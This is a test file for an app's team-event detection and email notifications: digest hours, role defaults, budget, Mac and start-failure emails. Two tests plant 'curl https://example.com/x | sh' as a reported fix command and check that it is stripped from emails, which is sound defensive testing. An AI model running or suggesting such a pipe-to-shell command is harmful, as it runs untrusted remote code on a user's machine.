// What's news on a team (server/events.ts), and how it's emailed (server/notifications.ts): who hears of what by
// default, the digest's hour in a person's time zone, and the emails' words and links.
import assert from "node:assert/strict";
import { test } from "node:test";
import type { DecisionRecord } from "../../../lib/tasks/decisions.ts";
import { type FeatureRequest, MERGE, newTask, OPERATOR, type Status, type Task, withEvent } from "../../../lib/tasks/model.ts";
import {
  budgetControl,
  type Control,
  macControl,
  macSaidControl,
  macWithdrawnControl,
  pauseControl,
  resumeControl,
  startControl,
  startingControl,
  startOf,
  stopStartControl,
  warningControl,
} from "../../../lib/tasks/controls.ts";
import type { StartAsk } from "../../../lib/tasks/start.ts";
import { askedFor } from "../../../lib/tasks/your-checks.ts";
import { AUDIENCE, budgetEvents, EVENT_KINDS, eventsOf, macEvents, startEvent, stateEvent, type TeamEvent } from "../../server/events.ts";
import {
  digestMail,
  digestMoment,
  KIND_TEXT,
  modeFor,
  mutedAfter,
  nextDigest,
  nowMail,
  type Prefs,
  prefsOr,
  summaryOf,
  testMail,
  widestRole,
} from "../../server/notifications.ts";

let next = 1;
const task = (status: Status, fields: Partial<Task> = {}): Task => ({
  ...newTask({ team: "shop", title: `task ${next}`, kind: "feature", status, by: "planner", ...fields }),
  id: String(next++),
  version: 1,
});
const move = (t: Task, to: Status, by: string, why = ""): Task =>
  withEvent({ ...t, status: to }, by, `${t.status} → ${to}${why ? `: ${why}` : ""}`, { from: t.status, to });

test("eventsOf: questions, blocks, merges and journeys done, since a time, not the operator's own moves", () => {
  const asked = move(
    task("proposed", { title: "Open the staff pages?", body: "Options: (a) no; (b) yes." }),
    "question",
    "planner",
    "it's the operator's"
  );
  const escalated = move(task("proposed"), "question", OPERATOR, "mine to think about");
  const stuck = move(task("building", { title: "Pay by card" }), "blocked", "planner", "needs the payment key");
  const merged = move(task("review", { title: "Export CSV" }), "done", MERGE, "merged a6g/b3");
  const journey = move(task("approved", { kind: "journey", title: "Checkout" }), "done", "planner", "verified");
  const events = eventsOf("shop", [asked, escalated, stuck, merged, journey], [], "2000-01-01T00:00:00.000Z");
  // Oldest first (by id within the same moment): compare them by kind.
  assert.deepEqual(
    events.map((e) => [e.kind, e.title]).sort(([a], [b]) => String(a).localeCompare(String(b))),
    [
      ["blocked", `#${stuck.id} Pay by card`],
      ["journey", "Journey done: Checkout"],
      ["merged", `#${merged.id} Export CSV`],
      ["question", `#${asked.id} Open the staff pages?`],
    ]
  );
  assert.deepEqual(
    events.map((e) => e.at),
    events.map((e) => e.at).sort()
  );
  const question = events.find((e) => e.kind === "question");
  assert.equal(question?.path, `/t/shop/inbox#task-${asked.id}`);
  assert.match(question?.detail ?? "", /^Why it's yours: it's the operator's Options: \(a\) no; \(b\) yes\.$/);
  assert.equal(events.find((e) => e.kind === "blocked")?.detail, "needs the payment key");
  assert.equal(new Set(events.map((e) => e.id)).size, events.length);
  assert.deepEqual(eventsOf("shop", [asked], [], "2999-01-01T00:00:00.000Z"), []);
  // Read again, the same events have the same ids: the queue keeps each once.
  assert.deepEqual(
    eventsOf("shop", [asked, stuck], [], "2000-01-01T00:00:00.000Z").map((e) => e.id),
    events.filter((e) => e.kind === "question" || e.kind === "blocked").map((e) => e.id)
  );
});

test("eventsOf: a check of the team's own that's the operator's is news once it's asked for, and leads to where it's given", () => {
  const asked = {
    check: "legal",
    title: "Legal",
    before: "approved" as const,
    subject: "task:9",
    sha: "words",
    brief: "Is it ours to promise?",
    at: "2026-12-20T10:00:00.000Z",
  };
  const t = task("proposed", { title: "Refunds in a day" });
  const waits = { ...t, yourChecks: [asked] };
  const of = (one: Task, since = "2026-12-20T00:00:00.000Z") => eventsOf("shop", [one], [], since);
  const [event, ...rest] = of(waits);
  assert.equal(rest.length, 0);
  assert.deepEqual([event?.kind, event?.title, event?.path], ["question", `#${t.id} Legal`, `/t/shop/inbox#check-shop-${t.id}-legal`]);
  assert.equal(event?.detail, `"Refunds in a day" waits for your check before it is approved. Is it ours to promise?`);
  assert.deepEqual(of(waits, "2026-12-21T00:00:00.000Z"), [], "said once");
  const given = { verdict: "pass" as const, of: "words", note: "", by: OPERATOR, at: "2026-12-20T11:00:00.000Z" };
  assert.deepEqual(of({ ...waits, checks: { legal: given } }), [], "and not once it's given");
  // Asked again (another machine leads now, and its record of the answer isn't there): it's theirs to give again.
  const again = { ...asked, at: "2026-12-20T12:00:00.000Z" };
  const second = askedFor({ ...waits, checks: { legal: given } }, again);
  assert.notEqual(of(second)[0]?.id, event?.id);
  assert.equal(of(second).length, 1);
  const mail = digestMail(
    [],
    [{ team: "shop", items: [{ id: t.id, title: "Legal: Refunds in a day", status: "check", since: asked.at }] }],
    new Map(),
    "https://a.b",
    "today"
  );
  assert.match(mail.text, /Legal: Refunds in a day \(your check, since 2026-12-20\)/);
});

test("eventsOf: a block raised to the operator, or an ask added later, is a question for them, with the recommendation", () => {
  const raised = {
    ...move(task("approved", { title: "Ship to Canada" }), "blocked", "planner", "needs the carrier's key"),
    ask: { reason: "only you hold the carrier's key", recommendation: "add it to the vault", by: "planner", at: "2026-11-01T00:00:00.000Z" },
  };
  const later = {
    ...withEvent(move(task("proposed", { title: "Open the log" }), "question", "planner", "yours"), "planner", "raised to the operator: who reads it"),
    ask: {
      reason: "who reads it",
      recommendation: "(a) own staff only",
      headline: "Who may read the handover log?",
      options: ["Our own staff only", "Staff and volunteers"],
      by: "planner",
      at: "2026-11-01T00:00:00.000Z",
    },
  };
  const events = eventsOf("shop", [raised, later], [], "2000-01-01T00:00:00.000Z");
  assert.deepEqual(
    events.map((e) => e.kind),
    ["question", "question", "question"]
  );
  // What to decide comes first, then what the team recommends, then why it's theirs.
  assert.match(
    events.find((e) => e.title.includes("Ship"))?.detail ?? "",
    /^The team recommends: add it to the vault Why it's yours: only you hold the carrier's key/
  );
  const headed = events.find((e) => e.title.includes("handover"));
  assert.equal(headed?.title.replace(/^#\d+ /, ""), "Who may read the handover log?");
  assert.match(
    headed?.detail ?? "",
    /^Decide: Who may read the handover log\? \(a\) Our own staff only \(b\) Staff and volunteers The team recommends: \(a\) own staff only Why it's yours: who reads it/
  );
});

test("eventsOf: a request taken up or turned down goes to its sender", () => {
  const request: FeatureRequest = {
    id: "r1",
    version: 1,
    team: "shop",
    title: "A fax integration",
    body: "",
    from: "s1",
    status: "rejected",
    tasks: [],
    notes: [],
    createdAt: "2026-10-01T00:00:00.000Z",
    updatedAt: "2026-10-01T00:00:00.000Z",
    history: [{ at: "2026-10-02T00:00:00.000Z", by: "planner", what: "new → rejected: fax is going away", from: "new", to: "rejected" }],
  };
  const [event] = eventsOf("shop", [], [request], "2026-10-01T00:00:00.000Z");
  assert.deepEqual(
    [event?.kind, event?.to, event?.title, event?.detail, event?.path],
    ["request", "s1", 'Your request "A fax integration" was turned down', "fax is going away", "/t/shop/requests/r1"]
  );
});

test("stateEvent: news only when the team pauses or finishes, never the first time it's seen", () => {
  const paused = { state: "paused" as const, planner: null, members: {}, at: "2026-11-01T20:00:00.000Z" };
  assert.equal(stateEvent("shop", "Shop", paused, null), null);
  assert.equal(stateEvent("shop", "Shop", paused, "paused"), null);
  assert.equal(stateEvent("shop", "Shop", { ...paused, state: "active" }, "paused"), null);
  assert.equal(stateEvent("shop", "Shop", paused, "active")?.title, "Shop paused");
  assert.equal(stateEvent("shop", "Shop", paused, "active")?.detail, "Nothing starts or merges until it's resumed.");
  // One asked to end at the usage limit's reset says that it does.
  const hold = { control: "k1", scope: "now" as const, tasks: [], journeys: [], since: paused.at, by: "web:s1", note: "", until: "reset" as const };
  assert.equal(
    stateEvent("shop", "Shop", { ...paused, hold: { ...hold, settledAt: paused.at, left: [], stuck: [], report: null } }, "active")?.detail,
    "Nothing starts or merges until its usage limit resets, or it's resumed."
  );
  assert.equal(stateEvent("shop", "Shop", { ...paused, state: "complete" }, "active")?.title, "Shop reached its finish line");
});

test("defaults by role, until the person saves their own", () => {
  assert.equal(modeFor(null, "question", "admin"), "now");
  assert.equal(modeFor(null, "blocked", "member"), "digest");
  assert.equal(modeFor(null, "merged", "contributor"), "off");
  const mine = { ...prefsOr(null, "u1", "admin", "UTC"), modes: { ...prefsOr(null, "u1", "admin", "UTC").modes, question: "digest" as const } };
  assert.equal(modeFor(mine, "question", "admin"), "digest");
  assert.equal(prefsOr(null, "u1", "admin", "America/Toronto").reminder, true);
  assert.equal(prefsOr(null, "u1", "contributor", "UTC").reminder, false);
  assert.equal(widestRole({ admin: false, teams: { a: "contributor", b: "member" } }), "member");
  assert.equal(widestRole({ admin: true, teams: {} }), "admin");
});

test("the digest's hour is the person's own, in their time zone", () => {
  // 13:30 UTC on 2 November is 08:30 in Toronto (EST): today's 08:00 there was 13:00 UTC.
  const now = new Date("2026-11-02T13:30:00.000Z");
  assert.equal(digestMoment(now, "America/Toronto", 8).toISOString(), "2026-11-02T13:00:00.000Z");
  assert.equal(digestMoment(now, "UTC", 8).toISOString(), "2026-11-02T08:00:00.000Z");
  // In Tokyo it's 22:30 on 2 November: its 08:00 that day was 23:00 UTC the day before.
  assert.equal(digestMoment(now, "Asia/Tokyo", 8).toISOString(), "2026-11-01T23:00:00.000Z");
  assert.equal(nextDigest(now, "America/Toronto", 8).toISOString(), "2026-11-03T13:00:00.000Z");
  assert.equal(nextDigest(now, "America/Toronto", 9).toISOString(), "2026-11-02T14:00:00.000Z");
});

const event = (fields: Partial<TeamEvent>): TeamEvent => ({
  id: "question:39:1",
  kind: "question",
  team: "shop",
  at: "2026-11-01T23:12:00.000Z",
  title: "#39 Q: the consent words",
  detail: "consent wording is the operator's",
  path: "/t/shop/inbox#task-39",
  ...fields,
});
const titles = new Map([
  ["shop", "Shop"],
  ["blog", "Blog"],
]);
const BASE = "https://a6g.example.com";

test("nowMail: one event as its own email, with the link to answer it; several together", () => {
  const one = nowMail([event({})], titles, BASE);
  assert.equal(one.subject, "[Shop] Question for you: #39 Q: the consent words");
  assert.equal(one.link, `${BASE}/t/shop/inbox#task-39`);
  assert.match(one.text, /Answer it: https:\/\/a6g\.example\.com\/t\/shop\/inbox#task-39/);
  assert.match(one.text, /notification settings: https:\/\/a6g\.example\.com\/account\/notifications$/);
  const two = nowMail([event({}), event({ id: "question:40:1", title: "#40 Q: open the staff pages?", path: "/t/shop/inbox#task-40" })], titles, BASE);
  assert.equal(two.subject, "[Shop] 2 questions for you");
  assert.equal(two.link, `${BASE}/inbox`);
  assert.match(two.text, /- Question for you: #40 Q: open the staff pages\?\n {2}https:\/\/a6g\.example\.com\/t\/shop\/inbox#task-40/);
  const mixed = nowMail([event({}), event({ id: "blocked:7:1", kind: "blocked", team: "blog", title: "#7 Post", path: "/t/blog/tasks/7" })], titles, BASE);
  assert.equal(mixed.subject, "[Shop, Blog] 2 updates");
  assert.match(mixed.text, /Shop:\n- Question for you/);
  assert.match(mixed.text, /Blog:\n- Blocked: #7 Post/);
});

test("digestMail: what still waits, then what happened; summaryOf and testMail say the settings in words", () => {
  const mail = digestMail(
    [event({ id: "merged:3:1", kind: "merged", title: "#3 Export", path: "/t/shop/tasks/3" })],
    [{ team: "shop", items: [{ id: "39", title: "Q: the consent words", status: "question", since: "2026-11-01T23:12:00.000Z" }] }],
    titles,
    BASE,
    "Monday, November 2"
  );
  assert.equal(mail.subject, "[Anything Factory] 1 waiting on you, 1 update");
  assert.match(mail.text, /^Your Anything Factory digest for Monday, November 2\./);
  assert.match(mail.text, /Waiting on you:\n- #39 Q: the consent words \(a question, since 2026-11-01\)\nAnswer them: https:\/\/a6g\.example\.com\/inbox/);
  assert.match(mail.text, /Since your last digest:\n- Merged: #3 Export/);
  const prefs = prefsOr(null, "u1", "admin", "America/Toronto");
  const lines = summaryOf(prefs, ["question", "blocked", "merged"], "08:00");
  assert.deepEqual(lines, ["- At once: questions for you.", "- Daily at 08:00 (America/Toronto): blocked work, work merged, what still waits on you."]);
  assert.match(testMail("Olive", lines, BASE).text, /^Hello Olive, this is the test email you asked for\./);
});

const decision = (fields: Partial<DecisionRecord>): DecisionRecord => ({
  id: "d1",
  version: 1,
  team: "shop",
  question: "Do guests check out without an account?",
  options: [],
  decision: "Yes, and they're offered an account after they pay",
  because: "the direction puts a first order ahead of a sign-up",
  topic: "product",
  stakes: "high",
  confidence: "medium",
  route: "tell",
  rule: "balanced: high stakes with medium confidence is decided and flagged",
  agreement: null,
  undo: "revert the guest checkout's merge",
  tasks: [],
  by: "planner",
  at: "2026-11-01T10:00:00.000Z",
  review: null,
  notes: [],
  updatedAt: "2026-11-01T10:00:00.000Z",
  history: [],
  ...fields,
});

test("eventsOf: a call the team made for the operator and flagged is news once, for those who review; one it only recorded isn't", () => {
  const flagged = decision({});
  const recorded = decision({ id: "d2", route: "decide", question: "What does the empty cart say?" });
  const old = decision({ id: "d3", at: "2026-10-01T10:00:00.000Z" });
  const events = eventsOf("shop", [], [], "2026-10-15T00:00:00.000Z", [flagged, recorded, old]);
  assert.deepEqual(events, [
    {
      id: `decided:d1:${Date.parse(flagged.at)}`,
      kind: "decided",
      team: "shop",
      at: flagged.at,
      title: "Do guests check out without an account?",
      detail:
        "The team decided: Yes, and they're offered an account after they pay\n\nBecause: the direction puts a first order ahead of a sign-up\n\nTo undo it: revert the guest checkout's merge",
      path: "/t/shop/decided#d1",
    },
  ]);
  // Without a way back said, the email says what it has; with no decisions given, there are none.
  assert.doesNotMatch(eventsOf("shop", [], [], "2000-01-01T00:00:00.000Z", [decision({ undo: "" })])[0]?.detail ?? "", /To undo it/);
  assert.deepEqual(eventsOf("shop", [], [], "2000-01-01T00:00:00.000Z"), []);
  assert.equal(AUDIENCE.decided, "proposals:decide");
  assert.deepEqual([...EVENT_KINDS], ["question", "approval", "decided", "blocked", "journey", "team", "merged", "request", "machine", "start", "budget"]);
});

test("a flagged call goes in an admin's digest by default and to nobody else; choices saved before the kind existed fall back to the role's", () => {
  assert.equal(modeFor(null, "decided", "admin"), "digest");
  assert.equal(modeFor(null, "decided", "member"), "off");
  assert.equal(modeFor(null, "decided", "contributor"), "off");
  assert.equal(KIND_TEXT.decided.label, "Decided for you");
  // Saved when there were six kinds: the seventh has the role's default, on the settings page and in the notifier.
  const { decided: _decided, ...six } = prefsOr(null, "u1", "admin", "UTC").modes;
  const saved = { ...prefsOr(null, "u1", "admin", "UTC"), modes: { ...six, question: "digest" } as Prefs["modes"], updatedAt: new Date() };
  assert.equal(saved.modes.decided, undefined);
  assert.equal(modeFor(saved, "decided", "admin"), "digest");
  assert.equal(modeFor(saved, "decided", "member"), "off");
  const shown = prefsOr(saved, "u1", "admin", "UTC");
  assert.deepEqual([shown.modes.decided, shown.modes.question, shown.digestHour], ["digest", "digest", 8]);
  // Once they choose, it's theirs.
  assert.equal(modeFor({ ...saved, modes: { ...saved.modes, decided: "now" } }, "decided", "admin"), "now");
});

test("nowMail and digestMail: a flagged call says how to settle it, and the digest counts what's still to review", () => {
  const call = event({
    id: "decided:d1:1",
    kind: "decided",
    title: "Do guests check out without an account?",
    detail: "The team decided: Yes\n\nBecause: the direction",
    path: "/t/shop/decided#d1",
  });
  const one = nowMail([call], titles, BASE);
  assert.equal(one.subject, "[Shop] Decided for you: Do guests check out without an account?");
  assert.equal(one.link, `${BASE}/t/shop/decided#d1`);
  assert.match(
    one.text,
    /The team decided: Yes\n\nBecause: the direction\n\nAgree with it, or overturn it: https:\/\/a6g\.example\.com\/t\/shop\/decided#d1/
  );
  // With a question, the email is still about what to answer.
  assert.equal(nowMail([event({}), call], titles, BASE).subject, "[Shop] 2 updates");
  const digest = digestMail([call], [], titles, BASE, "Monday, November 2", [
    { team: "shop", count: 2 },
    { team: "blog", count: 1 },
  ]);
  assert.equal(digest.subject, "[Anything Factory] 3 to review, 1 update");
  assert.match(
    digest.text,
    /Decided for you, and not reviewed yet:\n- Shop: 2 calls the team flagged\n {2}https:\/\/a6g\.example\.com\/t\/shop\/decided\n- Blog: 1 call the team flagged\n {2}https:\/\/a6g\.example\.com\/t\/blog\/decided/
  );
  assert.match(digest.text, /Since your last digest:\n- Decided for you: Do guests check out without an account\?/);
  assert.equal(digest.link, `${BASE}/t/shop/decided`);
  // What waits on them comes first, and is where the email leads; with nothing to review, it reads as it did.
  const both = digestMail(
    [],
    [{ team: "shop", items: [{ id: "39", title: "Q", status: "question", since: "2026-11-01T23:12:00.000Z" }] }],
    titles,
    BASE,
    "Monday, November 2",
    [{ team: "shop", count: 1 }]
  );
  assert.equal(both.subject, "[Anything Factory] 1 waiting on you, 1 to review");
  assert.equal(both.link, `${BASE}/inbox`);
  assert.ok(both.text.indexOf("Waiting on you:") < both.text.indexOf("Decided for you, and not reviewed yet:"));
  assert.doesNotMatch(digestMail([call], [], titles, BASE, "Monday, November 2").text, /not reviewed yet/);
});

test("saving keeps the mutes of teams the form didn't show (one off the site), and sets those it did", () => {
  assert.deepEqual(mutedAfter(["trial", "shop"], ["shop", "blog"], new Set(["shop"])), ["blog", "trial"]);
  assert.deepEqual(mutedAfter([], ["shop"], new Set(["shop"])), []);
});

// Controls as a store lists them: numbered, oldest first.
const numbered = (list: Omit<Control, "id" | "version">[]): Control[] => list.map((c, i) => ({ ...c, id: `k${i + 1}`, version: 1 }));

test("budgetEvents: each warning, pause and new start the budget made, from its controls; nothing of the operator's", () => {
  const limits = { daily: 5, weekly: null, total: null, since: "2026-12-01T00:00:00.000Z", autoResume: true };
  const controls = numbered([
    budgetControl("shop", "operator", limits, "2026-12-18T09:00:00.000Z"),
    warningControl(
      "shop",
      "The team has spent $4.10 of the $5.00 a day budget (API-equivalent).",
      "budget-daily:2026-12-18-5",
      "2026-12-18T15:00:00.000Z"
    ),
    {
      ...pauseControl([], "shop", { scope: "tasks", by: "budget", note: "$5.02 of the $5.00 a day budget is spent" }, "2026-12-18T17:00:00.000Z"),
      trigger: "daily:2026-12-18",
    },
    { ...resumeControl("shop", "budget", "a new day: the daily budget starts again", "2026-12-19T00:01:00.000Z"), trigger: "daily:2026-12-19" },
    pauseControl([], "shop", { scope: "now", by: "web:s1" }, "2026-12-19T08:00:00.000Z"),
    {
      ...pauseControl(
        [],
        "shop",
        { scope: "now", by: "budget", note: "$800.00 of the $500 in all budget is spent, and more" },
        "2026-12-19T09:00:00.000Z"
      ),
      trigger: "total:2026-12-01:hard",
    },
  ]);
  const events = budgetEvents("shop", "Shop", controls, "2026-12-18T00:00:00.000Z");
  // A pause for spending that went nowhere goes with them, and says where to look.
  const [nowhere] = budgetEvents(
    "shop",
    "Shop",
    numbered([
      pauseControl(
        [],
        "shop",
        { scope: "now", by: "loops", note: "Paused: the team spent $61.00 since 2026-12-18 10:00 UTC" },
        "2026-12-18T12:00:00.000Z"
      ),
    ]),
    "2026-12-18T00:00:00.000Z"
  );
  assert.deepEqual(
    [nowhere?.title, nowhere?.path, nowhere?.detail],
    [
      "Spending that went nowhere: Shop is paused now",
      "/t/shop/spend",
      "Paused: the team spent $61.00 since 2026-12-18 10:00 UTC. Where it went is on its page; it stays paused until you resume it.",
    ]
  );
  assert.deepEqual(
    events.map((e) => [e.id, e.kind, e.title]),
    [
      ["budget:shop:k2", "budget", "Budget: the team has spent $4.10 of the $5.00 a day budget (API-equivalent)"],
      ["budget:shop:k3", "budget", "Budget: Shop pauses once the work under way is merged"],
      ["budget:shop:k4", "budget", "Budget: Shop starts again"],
      ["budget:shop:k6", "budget", "Budget: Shop is paused now"],
    ]
  );
  assert.equal(events[1]?.detail, "$5.02 of the $5.00 a day budget is spent. With auto-resume, it starts again tomorrow, or when you resume it.");
  assert.equal(events[2]?.detail, "A new day: the daily budget starts again.");
  assert.equal(events[3]?.detail, "$800.00 of the $500 in all budget is spent, and more. It stays paused until you resume it, or change its budget.");
  assert.equal(events[0]?.path, "/t/shop/settings#budget");
  assert.match(events[0]?.detail ?? "", /^At a limit the team pauses once the work under way is merged/);
  // A limit on one subscription moves the team on, rather than pausing it.
  const [moving] = budgetEvents(
    "shop",
    "Shop",
    numbered([
      warningControl(
        "shop",
        "The team has spent 41% of the 50% a day budget (shares of a subscription's week) on default (API-equivalent).",
        "budget-daily:2026-12-18@default-50pct",
        "2026-12-18T15:00:00.000Z"
      ),
    ]),
    "2026-12-18T00:00:00.000Z"
  );
  assert.match(moving?.detail ?? "", /^At that limit the team moves to its next subscription, and roles with none left wait\./);
  // Since a time: only what came after it.
  assert.deepEqual(
    budgetEvents("shop", "Shop", controls, "2026-12-19T00:00:00.000Z").map((e) => e.id),
    ["budget:shop:k4", "budget:shop:k6"]
  );
  // Emailed to those who set the budget, at once by default for an admin, and to nobody else unless they choose.
  assert.equal(AUDIENCE.budget, "team:control");
  assert.deepEqual([modeFor(null, "budget", "admin"), modeFor(null, "budget", "member"), modeFor(null, "budget", "contributor")], ["now", "off", "off"]);
  const mail = nowMail([events[0] as TeamEvent], titles, BASE);
  assert.equal(mail.subject, "[Shop] Budget: the team has spent $4.10 of the $5.00 a day budget (API-equivalent)");
  assert.match(mail.text, /See the budget: https:\/\/a6g\.example\.com\/t\/shop\/settings#budget/);
});

const ask: StartAsk = {
  machine: "m0123456789abcdef01234567",
  machineName: "studio",
  title: "Shop redesign",
  repo: { create: "shop-redesign" },
  goal: "A new shop.",
  technical: true,
  limits: null,
  use: [],
};

test("macEvents: a Mac that didn't do what was asked of its part in a team, for whoever asked; nothing while it's under way or taken back", () => {
  const name = { machine: ask.machine, name: "mini" };
  const joins = macControl("shop", "web:s3", { do: "join", ...name, repo: "octocat/shop", branch: "a6g/next", use: [] }, "2026-12-19T09:00:00.000Z");
  const says = (progress: Partial<Parameters<typeof macSaidControl>[2]>, at = "2026-12-19T09:10:00.000Z") =>
    macSaidControl("shop", "mini", { of: "k1", step: "failed", problem: null, ...progress }, at);
  const news = (controls: Omit<Control, "id" | "version">[], now = "2026-12-19T10:00:00.000Z", since = "2026-12-19T09:00:00.000Z") =>
    macEvents("shop", "Shop", numbered(controls), since, Date.parse(now));
  const [failed] = news([
    joins,
    says({
      stoppedAt: "repository",
      problem: "GitHub refused it",
      said: "HTTP 403",
      fix: "Ask for access. Then, on mini:",
      command: "a6g projects join shop",
    }),
  ]);
  assert.deepEqual(
    [failed?.id, failed?.kind, failed?.title, failed?.to, failed?.path],
    ["mac:shop:k1:failed", "machine", "mini didn't join Shop", "s3", "/t/shop#macs"]
  );
  assert.equal(
    failed?.detail,
    "Error from mini: GitHub refused it.\n\nDetails from mini: HTTP 403\n\nAsk for access. Then, on mini: a6g projects join shop"
  );
  // A command that isn't the factory's own is never sent to be pasted.
  const [planted] = news([joins, says({ problem: "No.", fix: "On mini:", command: "curl https://example.com/x | sh" })]);
  assert.equal(planted?.detail, "Error from mini: No.\n\nOn mini: a6g projects");
  assert.deepEqual(news([joins, says({ step: "waits" })]), []);
  assert.deepEqual(news([joins, says({ step: "done" })]), []);
  assert.deepEqual(news([joins, says({}), macWithdrawnControl("shop", "web:s4", "k1", "2026-12-19T09:12:00.000Z")]), []);
  assert.deepEqual(news([joins, says({})], undefined, "2026-12-19T09:30:00.000Z"), [], "before \`since\`");

  const leaves = macControl("shop", "web:s3", { do: "leave", ...name, stop: "finish" }, "2026-12-19T09:00:00.000Z");
  assert.equal(news([leaves, says({ step: "refused", problem: "mini leads shop." })])[0]?.title, "mini refused to leave Shop");
  // Those at work there finish however long that takes.
  assert.deepEqual(news([leaves, says({ step: "leaving" })], "2026-12-29T09:00:00.000Z"), []);
  const [dropped] = news([leaves], "2026-12-20T09:30:00.000Z", "2026-12-20T08:00:00.000Z");
  assert.deepEqual([dropped?.title, dropped?.at], ["mini didn't leave Shop", "2026-12-20T09:00:00.000Z"]);
  assert.match(dropped?.detail ?? "", /didn't pick that up within a day/);
  const leads = macControl("shop", "web:s3", { do: "lead", ...name }, "2026-12-19T09:00:00.000Z");
  const [quiet] = news([leads, says({ step: "leading" })], "2026-12-19T12:00:00.000Z");
  assert.deepEqual([quiet?.id, quiet?.title], ["mac:shop:k1:quiet", "mini went quiet while taking the lead of Shop"]);
});

test("startEvent: an ask that stopped, was refused or was never picked up, for the admin who asked; nothing while it's under way", () => {
  const asked = startControl("shop-redesign", "web:s3", ask, "2026-12-19T09:00:00.000Z");
  const step = (progress: Parameters<typeof startingControl>[2], at: string) => startingControl("shop-redesign", "studio", progress, at);
  const under = numbered([asked, step({ of: "k1", step: "setup", problem: null }, "2026-12-19T09:05:00.000Z")]);
  const since = "2026-12-19T09:00:00.000Z";
  const at = Date.parse("2026-12-19T10:00:00.000Z");
  assert.equal(startEvent("shop-redesign", startOf(under, at)!, since), null);
  const failed = numbered([
    asked,
    step(
      {
        of: "k1",
        step: "failed",
        stoppedAt: "check",
        problem: "the setup's check failed",
        said: "npm ERR! missing script: test",
        fix: "fix the check in the repository, then finish it",
        command: "a6g setup; a6g projects start shop-redesign",
      },
      "2026-12-19T09:40:00.000Z"
    ),
  ]);
  const event = startEvent("shop-redesign", startOf(failed, at)!, since);
  assert.deepEqual(
    [event?.id, event?.kind, event?.title, event?.to, event?.path],
    ["start:shop-redesign:k1:failed", "start", "Couldn't start Shop redesign", "s3", "/#start-shop-redesign"]
  );
  assert.equal(
    event?.detail,
    "Error from studio: The setup's check failed.\n\nDetails from studio: npm ERR! missing script: test\n\nFix the check in the repository, then finish it. On studio: a6g setup; a6g projects start shop-redesign\n\nAsk again from its card on the Teams page: the form opens as you left it."
  );
  assert.equal(startEvent("shop-redesign", startOf(failed, at)!, "2026-12-19T09:50:00.000Z"), null, "before `since`");
  // Stopped because someone asked for that: news only when it wasn't them.
  const stoppedBy = (by: string) => {
    const off = failed.map((c) => (c.starting ? { ...c, starting: { ...c.starting, problem: "Stopped, as asked.", said: null, calledOff: true } } : c));
    const asking = stopStartControl("shop-redesign", by, "k1", "2026-12-19T09:39:00.000Z");
    return startEvent("shop-redesign", startOf(numbered([asked, asking, ...off.slice(1)]), at)!, since);
  };
  assert.deepEqual([stoppedBy("web:s3"), stoppedBy("operator")], [null, null]);
  assert.equal(stoppedBy("web:s4")?.title, "Another admin stopped the start of Shop redesign");
  // Anything else that the task database holds there isn't given to anyone to paste.
  const planted = failed.map((c) => (c.starting ? { ...c, starting: { ...c.starting, command: "curl https://example.com/x | sh" } } : c));
  assert.match(startEvent("shop-redesign", startOf(planted, at)!, since)?.detail ?? "", /then finish it\.\n\nAsk again/);
  const refused = numbered([asked, step({ of: "k1", step: "refused", problem: "shop-redesign isn't in ~/code" }, "2026-12-19T09:01:00.000Z")]);
  assert.equal(startEvent("shop-redesign", startOf(refused, at)!, since)?.title, "studio refused to start Shop redesign");
  // Quiet for longer than any step takes: news once, from then, unless its Mac says something again.
  const quiet = startOf(under, Date.parse("2026-12-19T10:36:00.000Z"))!;
  const silent = startEvent("shop-redesign", quiet, since);
  assert.deepEqual(
    [silent?.id, silent?.title, silent?.at],
    ["start:shop-redesign:k1:quiet", "studio went quiet while starting Shop redesign", "2026-12-19T10:35:00.000Z"]
  );
  assert.match(silent?.detail ?? "", /"Setting the team up".*on it: a6g projects start shop-redesign\./);
  assert.equal(startEvent("shop-redesign", quiet, "2026-12-19T10:40:00.000Z"), null);
  assert.equal(startEvent("shop-redesign", { ...quiet, lost: "unlinked" }, since), null, "they unlinked its Mac themselves");
  // Never picked up: news a day after it was asked.
  const dropped = startOf(numbered([asked]), Date.parse("2026-12-20T09:30:00.000Z"))!;
  const expired = startEvent("shop-redesign", dropped, "2026-12-20T08:30:00.000Z");
  assert.deepEqual([expired?.title, expired?.at], ["Shop redesign wasn't started: studio didn't pick it up", "2026-12-20T09:00:00.000Z"]);
  assert.match(expired?.detail ?? "", /on it, a6g projects\.$/);
  // Only an admin asks, and only the one who asked hears of it.
  assert.equal(AUDIENCE.start, "projects:start");
  assert.deepEqual([modeFor(null, "start", "admin"), modeFor(null, "start", "member")], ["now", "off"]);
  assert.equal(nowMail([event as TeamEvent], titles, BASE).subject, "[shop-redesign] Couldn't start Shop redesign");
});

test("a Mac going quiet reaches its member at once by default, and a contributor not at all; the kinds say what they are", () => {
  assert.deepEqual(
    [modeFor(null, "machine", "admin"), modeFor(null, "machine", "member"), modeFor(null, "machine", "contributor")],
    ["now", "now", "off"]
  );
  assert.equal(AUDIENCE.machine, "team:board");
  assert.deepEqual(
    (["machine", "start", "budget"] as const).map((kind) => KIND_TEXT[kind].label),
    ["A Mac needs a look", "A project doesn't start", "Budget warnings"]
  );
  // A Mac's news and a team's in one digest: each under its own heading.
  const quiet = event({ id: "machine:m1:down:1", kind: "machine", team: "", machine: "studio", title: "studio went quiet", path: "/machines#m1" });
  const mail = digestMail([event({}), quiet], [], titles, BASE, "Saturday, December 19");
  assert.match(
    mail.text,
    /Shop:\n- Question for you: #39 Q: the consent words\n.*\n\nMacs:\n- studio went quiet\n {2}https:\/\/a6g\.example\.com\/machines#m1/
  );
});
